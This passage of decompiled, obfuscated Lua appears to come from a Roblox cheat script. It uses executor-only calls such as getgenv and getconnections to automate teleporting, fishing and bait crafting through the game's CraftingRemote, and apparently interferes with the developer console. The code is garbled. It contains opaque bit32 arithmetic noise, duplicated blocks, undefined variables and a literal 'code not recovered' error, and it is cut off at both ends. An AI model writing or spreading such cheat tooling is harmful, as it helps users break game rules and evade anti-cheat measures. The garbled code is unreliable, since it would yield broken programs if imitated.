				while type(r3_2) == "number" do
					if type(r4_1) == "string" then
						r16[r4_1] = true
						local ok5, v5_2, v5_3 = gen63()
						if ok5 then
							r3_2 = v5_2
							r4_1 = v5_3
							continue
						end
						loopExit = 1
						break
					end
					break
				end
				if loopExit == 1 then
					loopExit2 = 1
					break
				end
				if type(r3_2) == "string" then
					loopExit2 = 2
					break
				end
			end
			if (loopExit2 ~= 1) and (loopExit2 == 2) then
				while true do
					local r8_3
					if r4_1 == true then
						r16[r3_2] = true
						local ok4, v4_2, v4_3 = v_1()
						if not ok4 then
							break
						end
						r3_2 = v4_2
						r4_1 = v4_3
						local loopExit3 = nil
						while type(r3_2) == "number" do
							r8_3 = "string"
							if type(r4_1) == r8_3 then
								r16[r4_1] = true
								local ok3, v3_2, v3_3 = v_1()
								if ok3 then
									r3_2 = v3_2
									r4_1 = v3_3
									continue
								end
								loopExit3 = 1
								break
							end
							break
						end
						if loopExit3 == 1 then
							break
						end
						if type(r3_2) == "string" then
							continue
						end
					end
					local loopExit5 = nil
					while true do
						local ok2, v2_2, v2_3 = v_1()
						if ok2 then
							r3_2 = v2_2
							r4_1 = v2_3
							local loopExit4 = nil
							while type(r3_2) == "number" do
								r8_3 = "string"
								if type(r4_1) == r8_3 then
									r16[r4_1] = true
									local ok1, v1_2, v1_3 = v_1()
									if ok1 then
										r3_2 = v1_2
										r4_1 = v1_3
										continue
									end
									loopExit4 = 1
									break
								end
								break
							end
							if loopExit4 == 1 then
								loopExit5 = 2
								break
							end
							if type(r3_2) ~= "string" then
								continue
							end
							break
						end
						loopExit5 = 1
						break
					end
					if (loopExit5 == 1) or (loopExit5 == 2) then
						break
					end
				end
			end
			local r6_2, r7_4, r8 = ipairs({ "Legendary Fish Bait", "Rare Fish Bait", "Common Fish Bait" })
			local r2_2 = nil
			for _, r8_2 in r6_2, r7_4, r8 do
				if not r16[r8_2] then
					continue
				end
				r2_2 = r2_2 or r8_2
				if r14[r8_2] and (r14[r8_2] > 0) then
					return r8_2
				end
			end
			if r2_2 then
				return r2_2
			end
			return "Common Fish Bait"
		end
	end
	fab_pc11467 = function()
		return function(...)
			local inventory = r130:WaitForChild("Stats" .. r22.Name).Inventory:WaitForChild("Inventory")
			if inventory.Value then
				if inventory.Value ~= "" then
					local r7, r8 = pcall(function()
						return r136:JSONDecode(inventory.Value)
					end)
					if r7 then
						if type(r8) ~= "table" then
							return 0
						end
						local r5_2 = r8["Common Fish Bait"]
						if r5_2 then
							return r5_2
						end
						return 0
					end
					return 0
				end
				return 0
			end
			return 0
		end
	end
	fab_pc1931 = function()
		return function(...)
			local inventory = r130:WaitForChild("Stats" .. r22.Name).Inventory:WaitForChild("Inventory")
			if inventory.Value then
				if inventory.Value ~= "" then
					local r2_2, r3 = pcall(function()
						return r136:JSONDecode(inventory.Value)
					end)
					local r3_1 = not r2_2
					if r2_2 then
						r3_1 = type(r3) ~= "table"
						if r3_1 then
							return {}
						end
					elseif r3_1 then
						return {}
					end
					local r12 = {}
					if getgenv().SelectedFish then
						local r2_3, r3_2, r4 = pairs(getgenv().SelectedFish)
						local gen30 = __astra_forgen(r2_3, r3_2, r4)
						for _, r3_3, r4_1 in gen30 do
							while true do
								if type(r3_3) == "string" then
									r3_3 = r3_3 or r4_1
								else
									r3_3 = r4_1
								end
								local r8_1 = r3[r3_3]
								if r8_1 then
									if 0 < r8_1 then
										table.insert(r12, r3_3)
										local ok1, v1_2, v1_3 = gen30()
										if ok1 then
											r3_3 = v1_2
											r4_1 = v1_3
											continue
										end
										return r12
									end
									break
								end
								break
							end
						end
						return r12
					end
					return r12
				end
				return {}
			end
			return {}
		end
	end
	if r2_230 ~= 2 then
		getgenv().TPIslandKillFirst = false
		getgenv().TPIslandKillDelay = 0.05
		getgenv().TPIslandOrderVer = 2
		getgenv().TPIslandKillFirst = getgenv().TPIslandKillFirst == true
		getgenv().TPIslandKillDelay = tonumber(getgenv().TPIslandKillDelay)
		getgenv().TPIslandOffset = Vector3.new(0, 40, 0)
		getgenv().IslandDropToGround = getgenv().IslandDropToGround ~= false
		getgenv().TPIslandHold = tonumber(getgenv().TPIslandHold)
		getgenv().TPIslandHoldAfter = tonumber(getgenv().TPIslandHoldAfter) or 0.1
		getgenv().TPIslandSetHP = tonumber(getgenv().TPIslandSetHP) or 100
		getgenv().TPIslandHeals = getgenv().TPIslandHeals or 0
		getgenv().TPIslandLog = getgenv().TPIslandLog ~= false
		getgenv().TPIslandTrips = getgenv().TPIslandTrips or 0
		getgenv().tpCharacter = makeTpCharacter()
		local r151_2 = (fab_pc7727)()
		getgenv().FishmanTPLoopToken = {}
		getgenv().TPIslandLoopToken = {}
		getgenv().LoopFishmanTP = r0
		getgenv().LoopIslandTP = (makeLoopIslandTP)()
		getgenv().TPToIsland = (makeTPToIsland)(r73, r151, table.find, "CoreGui", r150, r70, r149)
		task.spawn((fab_pc7562()))
		local r152_2 = fab_pc7564()
		TweenToGeppo = makeTweenToGeppo()
		task.spawn(((fab_pc7568)(r152, r69, r130, r22, r70)))
		TweenToFishing = makeTweenToFishing()
		getgenv().FishingSpotRange = tonumber(getgenv().FishingSpotRange) or 25
		getgenv().FishingCastMaxLife = tonumber(getgenv().FishingCastMaxLife) or 45
		getgenv().FishingArrivalFails = 0
		getgenv().FishingDeadCasts = 0
		getgenv().FishingBusy = false
		getgenv().LastCastAt = tick()
		getgenv().ThrowsAccepted = 0
		getgenv().ThrowsRefused = 0
		getgenv().FishingBlockReason = "starting up"
		getgenv().nearFishingSpot = (fab_pc7622)(r22)
		getgenv().WorldScrollCF = CFrame.new(-7348.31445, 3.27369881, -14951.8105, -0.921339214, -4.67211914e-09, 0.388759613, 1.0531612e-08, 1, 3.69773652e-08, -0.388759613, 3.81629626e-08, -0.921339214)
		TweenToWorldScroll = makeTweenToWorldScroll()
		TweenToRodShop = makeTweenToRodShop()
		TweenToYetiSafePlace = makeTweenToYetiSafePlace()
		;(fab_pc7657)(r130, "DevConsoleWindow", r69, r48)
		local r15_16 = fab_pc7658()
		local r16_30 = fab_pc7659()
		getgenv().NPCListRange = getgenv().NPCListRange or 1500
		local r2_252 = getgenv()
		r4_153 = fab_pc7807()
		r2_252.NearbyNPCNames = r4_153
		if getgenv().NPCOffsetY ~= r0 then
			if getgenv().NPCShuffleStuds == r0 then
				getgenv().NPCShuffleStuds = r4_153
			end
			if getgenv().NPCShufflePeriod ~= 0.5 then
				if getgenv().NPCShufflePeriod ~= r0 then
				end
			else
				r106_2 = r106_2 < 4520
				if getgenv().NPCShufflePeriod == r0 then
				end
			end
		else
			if getgenv().NPCShuffleStuds == r0 then
				getgenv().NPCShuffleStuds = r4_153
			end
			if getgenv().NPCShufflePeriod == 0.5 then
				r106_2 = r106_2 < 4520
			end
			if getgenv().NPCShufflePeriod == r0 then
			end
		end
		if getgenv().NPCFeintRetry == r0 then
		end
		task.spawn(((fab_pc7694)(r69, r70, r22, r16, r15)))
		task.spawn(((fab_pc7697)("0", "9", r16)))
		local r17_13 = (fab_pc7842)()
		getgenv().RodTravelHold = false
		getgenv().RodUnequips = getgenv().RodUnequips or 0
		getgenv().UnequipRod = makeUnequipRod()
		local _ = fab_pc11465()
		local _ = fab_pc11467()
		r10_25 = {}
		local r2_265, r3_145, r4_161 = ipairs(r57_3)
		local t9456_14173_1_1, t9456_14173_1_2, t9456_14173_1_3 = v_1()
		if t9456_14173_1_1 then
			r10_25 = markEachTrue(t9456_14173_1_3, r10_25)
		end
		local _ = fab_pc1931()
		return r97(r96_1, "getconnections")
	else
	end
end
do
	r140_1[8] = r2_230(r9_28, r10_22, -12220.3349609375)
	r140_1[9] = CFrame.new(1766.9853515625, -78.586860656738281, -12220.3349609375)
	r140_1[10] = CFrame.new(1767.556884765625, -78.635017395019531, -12229.681640625)
	r140_1[11] = CFrame.new(1780.388427734375, -93.925025939941406, -12241.30078125)
	r140_1[12] = CFrame.new(1778.657470703125, -93.925018310546875, -12276.439453125)
	r1_7 = (r32_2 ~= 1) + r800001_10
	r140_1[13] = CFrame.new(1811.5390625, -93.925018310546875, -12276.521484375)
	r140_1[14] = CFrame.new(1811.4912109375, -93.925018310546875, -12298.3359375)
	r140_1[15] = CFrame.new(1847.0653076171875, -93.925018310546875, -12298.779296875)
	r140_1[16] = CFrame.new(1847.382568359375, -93.925018310546875, -12306.6259765625)
	r140_1[17] = CFrame.new(1822.86474609375, -93.925018310546875, -12306.5029296875)
	r140_1[18] = CFrame.new(1820.7886962890625, -93.925025939941406, -12320.0830078125)
	r140_1[19] = CFrame.new(1820.9337158203125, -77.593971252441406, -12318.828125)
	r140_1[20] = CFrame.new(1821.0450439453125, -76.780654907226562, -12327.599609375)
	r140_1[21] = CFrame.new(1821.0450439453125, -92.591453552246094, -12327.599609375)
	r9_29 = 1793.72681
	r10_23 = -92.76199
	r140_1[22] = CFrame.new(r9_29, r10_23, -12327.4541, -1, 0, 0, 0, 1, 0, 0, 0, -1)
	TweenToFishManIsland = makeTweenToFishManIsland()
	TweenAboveFishman = makeTweenAboveFishman()
	TweenToLeaveFishman = makeTweenToLeaveFishman()
	TweenToHaki = makeTweenToHaki()
	TweenToBecky = makeTweenToBecky()
	TweenToImpelRaid = makeTweenToImpelRaid()
	getgenv().GroundRayDown = getgenv().GroundRayDown or 1000
	getgenv().GroundRayLift = getgenv().GroundRayLift or 3
	r800001_11 = r800001_10 - r1_7
	getgenv().GroundRayLayers = getgenv().GroundRayLayers or 8
	getgenv().GroundRayLog = getgenv().GroundRayLog ~= false
	getgenv().GroundDrops = getgenv().GroundDrops or 0
	getgenv().GroundRaySkipWater = getgenv().GroundRaySkipWater ~= false
	r2_246 = getgenv()
	r800001_12 = r800001_11 + r1_7
	r2_246.GroundRayWaterHits = getgenv().GroundRayWaterHits or 0
	getgenv().isWaterPart = fab_pc13055()
	getgenv().standableHit = (fab_pc13014)(r141)
	r144_3 = (fab_pc13018)(r142)
	r149_1 = (fab_pc13019)(r65, r144)
	getgenv().IslandTopMargin = tonumber(getgenv().IslandTopMargin) or 20
	r2_248 = getgenv()
	r3_139 = bit32.band(127562755, r1_7)
	while true do
		r800002_10 = r3_139
		r2_248.IslandAirHover = tonumber(getgenv().IslandAirHover) or 30
		getgenv().IslandSurfaceDepth = tonumber(getgenv().IslandSurfaceDepth) or 150
		getgenv().IslandSeaLifts = getgenv().IslandSeaLifts or 0
		getgenv().GetSafeCFrameToGo = (makeGetSafeCFrameToGo)(r144, r97, r167)
		getgenv().TPIslandKill = getgenv().TPIslandKill ~= false
		r2_251 = getgenv().TPIslandOrderVer
		r800002_11 = bit32.band(r800002_10, r1_7)
		if (r2_251 ~= 2) then
			break
		end
		r140_1[8] = r2_251(r9_29, r10_23, -12220.3349609375)
		r140_1[9] = CFrame.new(1766.9853515625, -78.586860656738281, -12220.3349609375)
		r140_1[10] = CFrame.new(1767.556884765625, -78.635017395019531, -12229.681640625)
		r140_1[11] = CFrame.new(1780.388427734375, -93.925025939941406, -12241.30078125)
		r140_1[12] = CFrame.new(1778.657470703125, -93.925018310546875, -12276.439453125)
		r1_7 = (r32_2 ~= 1) + r800001_12
		r140_1[13] = CFrame.new(1811.5390625, -93.925018310546875, -12276.521484375)
		r140_1[14] = CFrame.new(1811.4912109375, -93.925018310546875, -12298.3359375)
		r800001_13 = bit32.bxor(r800001_12, r800002_11)
		r140_1[15] = CFrame.new(1847.0653076171875, -93.925018310546875, -12298.779296875)
		r140_1[16] = CFrame.new(1847.382568359375, -93.925018310546875, -12306.6259765625)
		r140_1[17] = CFrame.new(1822.86474609375, -93.925018310546875, -12306.5029296875)
		r140_1[18] = CFrame.new(1820.7886962890625, -93.925025939941406, -12320.0830078125)
		r140_1[19] = CFrame.new(1820.9337158203125, -77.593971252441406, -12318.828125)
		r140_1[20] = CFrame.new(1821.0450439453125, -76.780654907226562, -12327.599609375)
		r140_1[21] = CFrame.new(1821.0450439453125, -92.591453552246094, -12327.599609375)
		r800002_13 = r800002_11 // 5
		r9_29 = 1793.72681
		r10_23 = -92.76199
		r140_1[22] = CFrame.new(r9_29, r10_23, -12327.4541, -1, 0, 0, 0, 1, 0, 0, 0, -1)
		TweenToFishManIsland = makeTweenToFishManIsland()
		TweenAboveFishman = makeTweenAboveFishman()
		TweenToLeaveFishman = makeTweenToLeaveFishman()
		TweenToHaki = makeTweenToHaki()
		TweenToBecky = makeTweenToBecky()
		TweenToImpelRaid = makeTweenToImpelRaid()
		getgenv().GroundRayDown = getgenv().GroundRayDown or 1000
		getgenv().GroundRayLift = getgenv().GroundRayLift or 3
		r800001_16 = r800001_13 - r1_7
		getgenv().GroundRayLayers = getgenv().GroundRayLayers or 8
		getgenv().GroundRayLog = getgenv().GroundRayLog ~= false
		getgenv().GroundDrops = getgenv().GroundDrops or 0
		getgenv().GroundRaySkipWater = getgenv().GroundRaySkipWater ~= false
		r2_280 = getgenv()
		r800001_12 = r800001_16 + r1_7
		r2_280.GroundRayWaterHits = getgenv().GroundRayWaterHits or 0
		getgenv().isWaterPart = fab_pc13055()
		getgenv().standableHit = (fab_pc13014)(r141)
		r144_3 = (fab_pc13018)(r142)
		r149_1 = (fab_pc13019)(r65, r144)
		getgenv().IslandTopMargin = tonumber(getgenv().IslandTopMargin) or 20
		r2_248 = getgenv()
		r3_139 = bit32.band(r800002_13, r1_7)
	end
	getgenv().TPIslandKillFirst = false
	getgenv().TPIslandKillDelay = 0.05
	getgenv().TPIslandOrderVer = 2
	getgenv().TPIslandKillFirst = getgenv().TPIslandKillFirst == true
	r2_253 = getgenv()
	r1_8 = r1_7 + r800001_12
	r4_154 = tonumber(getgenv().TPIslandKillDelay)
	if not (r4_154) then
		r46_4 = upv5.Events
	end
	r2_253.TPIslandKillDelay = r4_154
	getgenv().TPIslandOffset = Vector3.new(0, 40, 0)
	getgenv().IslandDropToGround = getgenv().IslandDropToGround ~= false
	getgenv().TPIslandHold = tonumber(getgenv().TPIslandHold)
	getgenv().TPIslandHoldAfter = tonumber(getgenv().TPIslandHoldAfter) or 0.1
	getgenv().TPIslandSetHP = tonumber(getgenv().TPIslandSetHP) or 100
	getgenv().TPIslandHeals = getgenv().TPIslandHeals or 0
	getgenv().TPIslandLog = getgenv().TPIslandLog ~= false
	getgenv().TPIslandTrips = getgenv().TPIslandTrips or 0
	getgenv().tpCharacter = makeTpCharacter()
	local r151_3 = (fab_pc7727)()
	getgenv().FishmanTPLoopToken = {}
	getgenv().TPIslandLoopToken = {}
	getgenv().LoopFishmanTP = r0
	r800002_14 = bit32.band(t7711_14463_2[1] * 59938 + bit32.lshift(bit32.band(t7711_14463_2[1] * 0 + bit32.rshift(t7711_14463_1[1], 16) * 59938, 65535), 16), 4294967295)
	getgenv().LoopIslandTP = (makeLoopIslandTP)()
	getgenv().TPToIsland = (makeTPToIsland)(r73, r151, table.find, "CoreGui", r150, r70, r149)
	task.spawn((fab_pc7562()))
	local r152_3 = fab_pc7564()
	TweenToGeppo = makeTweenToGeppo()
	task.spawn(((fab_pc7568)(r152, r69, r130, r22, r70)))
	TweenToFishing = makeTweenToFishing()
	getgenv().FishingSpotRange = tonumber(getgenv().FishingSpotRange) or 25
	getgenv().FishingCastMaxLife = tonumber(getgenv().FishingCastMaxLife) or 45
	getgenv().FishingArrivalFails = 0
	getgenv().FishingDeadCasts = 0
	getgenv().FishingBusy = false
	getgenv().LastCastAt = tick()
	getgenv().ThrowsAccepted = 0
	local r1_9 = r1_8 + r800002_14
	getgenv().ThrowsRefused = 0
	getgenv().FishingBlockReason = "starting up"
	local r153_3 = (fab_pc7622)(r22)
	r800002_15 = r800002_14 // 244
	getgenv().nearFishingSpot = r153_3
	getgenv().WorldScrollCF = CFrame.new(-7348.31445, 3.27369881, -14951.8105, -0.921339214, -4.67211914e-09, 0.388759613, 1.0531612e-08, 1, 3.69773652e-08, -0.388759613, 3.81629626e-08, -0.921339214)
	TweenToWorldScroll = makeTweenToWorldScroll()
	local r8_74 = CFrame.new(-1342.781128, 4.125026, -4983.008789, -0.951877, 0, 0.30648, 0, 1, 0, -0.30648, 0, -0.951877)
	r800001_18 = bit32.band(r800001_17, r800002_15)
	local r13_14 = function(...)
		local r4 = game.PlaceId ~= 7465136166
		if r4 then
			return game.PlaceId ~= 116480749200627
		end
		return r4
	end
	TweenToRodShop = makeTweenToRodShop()
	TweenToYetiSafePlace = makeTweenToYetiSafePlace()
	r1_10 = r1_9 + r800002_15
	local r14_6 = (fab_pc7657)(r130, "DevConsoleWindow", r69, r48)
	local r15_17 = fab_pc7658()
	local r16_31 = fab_pc7659()
	getgenv().NPCListRange = getgenv().NPCListRange or 1500
	local r2_282 = getgenv()
	r4_176 = fab_pc7807()
	r2_282.NearbyNPCNames = r4_176
	if getgenv().NPCOffsetY == r0 then
		r800002_15 = r106_2
	end
	if getgenv().NPCShuffleStuds == r0 then
		getgenv().NPCShuffleStuds = r4_176
	end
	if getgenv().NPCShufflePeriod == 0.5 then
		r800002_15 = r106_2
		r106_2 = r106_2 < 4520
	end
	if getgenv().NPCShufflePeriod == r0 then
		r800002_15 = r106_2
	end
	local nPCFeintRetry = getgenv().NPCFeintRetry
	r800002_16 = bit32.bor(r800002_15, 3823264844)
	task.spawn(((fab_pc7694)(r69, r70, r22, r16, r15)))
	task.spawn(((fab_pc7697)("0", "9", r16)))
	local r17_14 = (fab_pc7842)()
	getgenv().RodTravelHold = false
	getgenv().RodUnequips = getgenv().RodUnequips or 0
	getgenv().UnequipRod = makeUnequipRod()
	r18_8 = fab_pc11465()
	local _ = fab_pc11467()
	r10_26 = {}
	local r2_288, r3_150, r4_179 = ipairs(r57_3)
	local t9456_14921_1_1, t9456_14921_1_2, t9456_14921_1_3 = v_1()
	if t9456_14921_1_1 then
		r57_3 = t9456_14921_1_2
		r58_5 = t9456_14921_1_3
		while true do
			r10_26[r58_5] = true
			local t4000_14927_1_1, t4000_14927_1_2, t4000_14927_1_3 = v_1()
			if not (t4000_14927_1_1) then
				break
			end
			r57_3 = t4000_14927_1_2
			r58_5 = t4000_14927_1_3
		end
	end
	local r20_5 = fab_pc1931()
	r800001_19 = r800001_18 // 7
	r4_180 = {
		Tigerfin = { "Common" },
		["Blue-Lip Grouper"] = { "Common" },
		["Crimson Snapper"] = { "Rare" },
	}
	r2_289 = {}
	r3_151 = r800001_19 == 1804069
	if not (r3_151) then
		return r97(r96_1, "getconnections")
	end
	r2_289[1] = r3_151
	r4_180["Crimson Polka Puffer"] = r2_289
	r4_180["Exotic Tigerfin"] = { "Rare" }
	r800002_17 = r800002_16 + r800001_19
	r4_180.Fangfish = { "Rare" }
	r4_180["Zebra Ribbon Angelfish"] = { "Rare" }
	r4_180["Candy Corn Squid"] = { "Rare" }
	r4_180["Golden Ribbon Angelfish"] = { "Legendary" }
	r4_180["Golden Tigerfin"] = { "Legendary" }
	r4_180.Anglerfish = { "Legendary" }
	r4_180.Swordfish = { "Legendary" }
	r4_180["Golden Polka Puffer"] = { "Legendary" }
	r4_180["Dark Skeletal Shark"] = { "Legendary" }
	r4_180["Jack-O'-Bite"] = { "Legendary" }
	local r2_290 = function(...)
		local r6_1 = r130:FindFirstChild("Stats" .. r22.Name)
		if r6_1 then
			local Inventory = r6_1:FindFirstChild("Inventory")
			local r10
			if Inventory then
				r10 = r6_1.Inventory:FindFirstChild("Inventory")
			else
				r10 = Inventory
			end
			if r10 and (r10.Value ~= "") then
				local r6_3, r7_2 = pcall(function()
					return r136:JSONDecode(r10.Value)
				end)
				if r6_3 then
					if type(r7_2) ~= "table" then
						return {}
					end
					return r7_2
				end
				return {}
			end
			return {}
		end
		return {}
	end
	getgenv().CraftMaxBait = tonumber(getgenv().CraftMaxBait) or 300
	r3_153 = getgenv()
	r800001_20 = bit32.band(1804069, r800002_17)
	r3_153.CraftDelay = tonumber(getgenv().CraftDelay) or 1
	getgenv().CraftPerInvoke = tonumber(getgenv().CraftPerInvoke) or 1
	r3_155 = getgenv()
	r10_30 = tonumber(getgenv().CraftConfirmWait)
	if not (r10_30) then
		r800002_17 = bit32.bxor(r800002_17, r800001_20) + 132612
		r10_30 = 3
	end
	r3_155.CraftConfirmWait = r10_30
	getgenv().LogCrafting = getgenv().LogCrafting ~= false
	getgenv().BaitsCrafted = 0
	getgenv().CraftAmountCommon = tonumber(getgenv().CraftAmountCommon) or 50
	r3_157 = getgenv()
	local r10_32 = tonumber
	local r11_21 = getgenv()
	r800001_21 = bit32.bxor(r800001_20, r800002_17)
	r3_157.CraftAmountRare = r10_32(r11_21.CraftAmountRare) or 50
	getgenv().CraftAmountLegendary = tonumber(getgenv().CraftAmountLegendary) or 50
	local craftAmountFor = function(...)
		local r1 = string.gsub(r37, " Fish Bait", "")
		if r1 ~= "Rare" then
			if r1 ~= "Legendary" then
				local CraftAmountCommon = getgenv().CraftAmountCommon
				if CraftAmountCommon then
					return CraftAmountCommon
				end
				return 50
			end
			local CraftAmountLegendary = getgenv().CraftAmountLegendary
			if CraftAmountLegendary then
				return CraftAmountLegendary
			end
			return 50
		end
		local CraftAmountRare = getgenv().CraftAmountRare
		if CraftAmountRare then
			return CraftAmountRare
		end
		return 50
	end
	getgenv().craftAmountFor = craftAmountFor
	local baitCount = function(...)
		local r1 = r2()
		if type(r1) ~= "table" then
			return 0
		end
		local r1_1 = tonumber(r1[r29])
		if r1_1 then
			return r1_1
		end
		return 0
	end
	getgenv().baitCount = baitCount
	local r10_35 = (function(upv1, upv3, upv4, upv5)
		return function(r25)
			local r7 = string.gsub(r25, " Fish Bait", "")
			local r9 = upv1()
			if type(r9) ~= "table" then
				return false, "inventory unreadable"
			end
			local r1 = tonumber(r9[r25]) or 0
			local craftMaxBait = getgenv().CraftMaxBait
			if craftMaxBait then
				if craftMaxBait <= r1 then
					return false, "bait is full"
				end
			elseif r1 >= 300 then
				return false, "bait is full"
			end
			local r10 = {}
			local r8 = {}
			for r2_3, r3_1 in pairs(upv3) do
				if r3_1[1] == r7 and (0 < (tonumber(r9[r2_3]) or 0)) then
					table.insert(r8, r2_3)
				end
			end
			table.sort(r8)
			if #r8 ~= 0 then
				local r3_2, r1_3, r2_5, r5_3, r5_4, r2_6, r2_8, r5_6, r2_9
				local function fab_10()
					return function()
						upv4:WaitForChild("CraftingRemote"):InvokeServer(unpack(r1_3))
					end
				end
				local function updateBaitsCrafted()
					r2_8 = tick() + (getgenv().CraftConfirmWait or 3)
					repeat
						task.wait(0.2)
						r5_6 = upv5(r25)
					until r5_6 > r3_2 or tick() > r2_8
					r2_9 = r5_6 - r3_2
					if r2_9 <= 0 then
						return false, "the server took the call but gave no bait back"
					end
					getgenv().BaitsCrafted = (getgenv().BaitsCrafted or 0) + r2_9
					return true, "crafted", r2_9
				end
				if r7 ~= "Rare" then
					r10[r7 .. " Fish"] = r8[1]
					r3_2 = tonumber(r9[r25]) or 0
					r1_3 = {}
					r2_5 = { BlueprintItem = r25, Method = "Craft", ExtraData = r10 }
					r5_3 = getgenv().CraftPerInvoke or 1
					r2_5.Count = r5_3
					r1_3[1] = r2_5
					r5_4 = fab_10()
					r2_6 = pcall(r5_4)
					if r2_6 then
						return updateBaitsCrafted()
					end
					return false, "CraftingRemote rejected the call"
				end
				local r2_4 = 0
				for _, r6_1 in ipairs(r8) do
					r10[r6_1] = "Rare Fish"
					r2_4 += 1
					if 2 <= r2_4 then
						break
					end
				end
				if r2_4 < 2 then
					local r3_3 = tonumber(r9[r8[1]])
					if r3_3 then
						if not (r3_3 < 2) then
							r3_2 = tonumber(r9[r25]) or 0
							r1_3 = {}
							r2_5 = { BlueprintItem = r25, Method = "Craft", ExtraData = r10 }
							r5_3 = getgenv().CraftPerInvoke or 1
							r2_5.Count = r5_3
							r1_3[1] = r2_5
							r5_4 = fab_10()
							r2_6 = pcall(r5_4)
							if r2_6 then
								return updateBaitsCrafted()
							end
							return false, "CraftingRemote rejected the call"
						end
					else
						r3_3 = 0
					end
					return false, string.format("only %d rare fish spare, 2 are needed", r3_3)
				end
				r3_2 = tonumber(r9[r25]) or 0
				r1_3 = {}
				r2_5 = { BlueprintItem = r25, Method = "Craft", ExtraData = r10 }
				r2_5.Count = getgenv().CraftPerInvoke or 1
				r1_3[1] = r2_5
				r5_4 = fab_10()
				if pcall(r5_4) then
					return updateBaitsCrafted()
				end
				return false, "CraftingRemote rejected the call"
			end
			return false, string.format("no %s fish to spend", string.lower(r7))
		end
	end)(r2, r4, r130, r9)
	getgenv().CraftSelectBait = r10_35
	r1_11 = r1_10 - 24285106
	getgenv().CraftNPCName = getgenv().CraftNPCName or "Blacksmith Sen"
	r800002_18 = r800002_17 - 2170936407
	getgenv().CraftRange = tonumber(getgenv().CraftRange) or 12
	getgenv().CraftTripTimeout = tonumber(getgenv().CraftTripTimeout) or 25
	getgenv().CraftWaitForCast = tonumber(getgenv().CraftWaitForCast) or 30
	getgenv().CraftFishingWait = tonumber(getgenv().CraftFishingWait) or 20
	getgenv().CraftRetryDelay = tonumber(getgenv().CraftRetryDelay) or 60
	getgenv().CraftRetryAt = 0
	getgenv().CraftingTrip = false
	getgenv().CraftTrips = 0
	local findCraftNPC = function(...)
		local NPCs = workspace:FindFirstChild("NPCs")
		if NPCs then
			local child_2 = NPCs.FindFirstChild
			local CraftNPCName = getgenv().CraftNPCName
			if CraftNPCName then
				return child_2(NPCs, CraftNPCName)
			end
			return child_2(NPCs, "Blacksmith Sen")
		end
		return nil
	end
	r800001_22 = bit32.bxor(r800001_21, 1886892525)
	getgenv().findCraftNPC = findCraftNPC
	local r12_13 = function(...)
		local r10 = r11()
		if r10 then
			local child = r10:FindFirstChild("HumanoidRootPart")
			if child then
				return child
			end
			return r10.PrimaryPart
		end
		return nil
	end
	local nearCraftNPC = function(...)
		local r11 = r12()
		local r9 = r22.Character
		local magnitude
		if r9 then
			r9 = r9:FindFirstChild("HumanoidRootPart")
			if r11 then
				if r9 then
					magnitude = (r11.Position - r9.Position).Magnitude
					return magnitude <= (getgenv().CraftRange or 12)
				end
				return false
			end
		elseif r11 then
			if r9 then
				magnitude = (r11.Position - r9.Position).Magnitude
				return magnitude <= (getgenv().CraftRange or 12)
			end
			return false
		end
		return false
	end
	getgenv().nearCraftNPC = nearCraftNPC
	local craftableCount = function(...)
		r8 = r8 or r2()
		if type(r8) ~= "table" then
			return 0
		end
		local r10 = string.gsub(r7, " Fish Bait", "")
		local r6 = r57(r10, r8)
		if r10 ~= "Rare" then
			return r6
		end
		return math.floor(r6 / 2)
	end
	getgenv().craftableCount = craftableCount
	local craftWorkPending = function(...)
		local r8 = r2()
		if type(r8) ~= "table" then
			return false, {}
		end
		local r12 = false
		local r14 = {}
		local gen33 = __astra_forgen(ipairs(r59()))
		for _, _, r4 in gen33 do
			local loopExit = nil
			while true do
				local r6, r7 = r60(r4, r8)
				if r6 > 0 then
					if not (r3(r4) <= r7) then
						loopExit = 1
						break
					end
					r14[r4] = r6
					r12 = true
					local ok1, v1_2, v1_3 = gen33()
					if ok1 then
						r4 = v1_3
						continue
					end
					break
				end
				loopExit = 1
				break
			end
			if loopExit == 1 then
				continue
			end
			break
		end
		return r12, r14
	end
	getgenv().craftWorkPending = craftWorkPending
	local r147 = task.spawn
	r147((function(upv2, upv3, upv4, upv5, upv6, upv7, upv8)
		return function(...)
			local state = 1
			local character, humanoid, r3, r2_1, craftRetryAt, r10, r2_5, r6_4, r14, r2_11, r7_4, r9_1, r2_3, r6_3, r5_6, r7_1, r2_9, r6_8, r2_17, r7_5, r9_2, r2_8, r6_7, r15, r6_5, r7_2, r2_7, craftTrips, r2_19, r7_7, craftRetryDelay
			while true do
				local function fab_3()
					return function()
						upv8()
						local s2 = task.wait
						local s3
						repeat
							s2(0.1)
							s2 = upv6
							s3 = upv6()
						until s3
						if not (s3.Parent) then return end
						TweenToCFrame({
							CFrame = s3.CFrame,
							Speed = getgenv().TweenSpeedFishing or 70,
							StopDistance = 5,
							TeleportOnClose = true,
							TeleportDistance = 6,
							Raycast = true,
						})
						if upv4.Enabled then
							local s3_1 = tick()
							while true do
								task.wait(0.2)
								if upv5() then
									break
								end
								if upv4.Enabled then
									local s5_1 = tick() - s3_1
									local craftTripTimeout = getgenv().CraftTripTimeout
									if craftTripTimeout then
										if not (craftTripTimeout < s5_1) and getgenv().AutoCraftSelectedBait then
											continue
										end
									elseif not (s5_1 > 25) then
										if getgenv().AutoCraftSelectedBait then
											continue
										end
									end
								end
								break
							end
							if upv5() then
								local s3_2
								s3_2, s3_2 = upv3()
								if s2 then
									r14 = upv7(s3_2)
									return
								end
							end
							return
						end
						error("code not recovered")
					end
				end
				local function chooseNextState7()
					r2_8 = getgenv()
					r6_7 = getgenv().CraftCutIns or 0
					r2_8.CraftCutIns = r6_7 + 1
					if getgenv().EndFishingSession then
						pcall(getgenv().EndFishingSession)
						task.wait(0.3)
					end
					state = 67
				end
				local function chooseNextState8()
					r15 = {}
					local r5_3, r6_2, r7 = pairs(r3)
					if v_1() then
						local t250_312_1 = t250_312_1
						r6_5 = t250_312_1[2]
						r7_2 = t250_312_1[3]
						state = 71
					else
						state = 73
					end
				end
				local function updateAlreadyTweenFishing()
					local r2_15 = pcall(function()
						r14 = upv7(r3)
					end)
					getgenv().AlreadyTweenFishing = false
					getgenv().CraftingTrip = false
					if r2_15 and not (r14 ~= 0) then
						r2_17 = getgenv()
						r7_5 = tick()
						r9_2 = getgenv().CraftRetryDelay or 60
						r2_17.CraftRetryAt = r7_5 + r9_2
					end
					state = 2
				end
				local function updateAlreadyTweenFishing2()
					local r2_6 = pcall(function()
						r14 = upv7(r3)
					end)
					getgenv().AlreadyTweenFishing = false
					getgenv().CraftingTrip = false
					if r2_6 and not (r14 ~= 0) then
						r2_11 = getgenv()
						r7_4 = tick()
						r9_1 = getgenv().CraftRetryDelay or 60
